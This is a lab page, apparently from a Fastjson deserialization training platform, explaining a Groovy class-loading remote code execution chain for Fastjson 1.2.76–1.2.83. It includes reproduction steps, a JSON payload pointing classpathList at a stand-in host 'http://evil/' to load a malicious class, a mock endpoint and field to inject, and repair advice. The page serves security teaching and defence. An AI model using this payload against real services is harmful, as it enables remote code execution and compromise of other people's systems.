---
id: groovy-rce
title: Groovy Class Loading RCE
category: RCE Chains
navLabel: Groovy RCE
navOrder: 23
learnOrder: 40
difficulty: Advanced
affected: "1.2.76~1.2.83"
dependencies: groovy
scenario: groovy-rce
businessEndpoint: /app/api/profile/save
businessField: prefs
summary: Cache CompilationFailedException, configure classpathList to point to a remote HTTP server, and load a malicious Groovy ASTTransformation to execute commands.
versions: 1.2.76~1.2.83
---

# Groovy Class Loading RCE

## Overview
Cache CompilationFailedException, configure classpathList to point to a remote HTTP server, and load a malicious Groovy ASTTransformation to execute commands.

> Applicable versions: 1.2.76~1.2.83 Dependency: groovy

## Principle
- First cache the exception class to bypass restrictions
- Point JavaStubCompilationUnit/CompilerConfiguration.classpathList to the remote class
- Load the ASTTransformation during compilation and execute its static block

## Call chain
Click "🔗View call chain" on the upper right to expand it layer by layer: entry → parsing/verification → gadget → sink.

## Trigger conditions
- The groovy dependency is present
- classpathList is controllable
- The malicious HTTP class is reachable

## Reproduction steps
1. Cache the exception class
2. Set the classpath to the remote class
3. Trigger compilation to load and execute the class

## Payload
```json
{"@type":"org.codehaus.groovy.control.ProcessingUnit","@type":"org.codehaus.groovy.tools.javac.JavaStubCompilationUnit","config":{"@type":"org.codehaus.groovy.control.CompilerConfiguration","classpathList":"http://evil/"}}
```

## Detection and Repair
- Upgrade Fastjson
- Detect remote addresses in classpathList
- Restrict Groovy compilation from loading external classes

## Business scenario binding
- Business endpoint: `/app/api/profile/save`
- Injection field: `prefs`
- Edit this field in "Business Scenario → Personal Center/Order Query" on the right to reproduce.
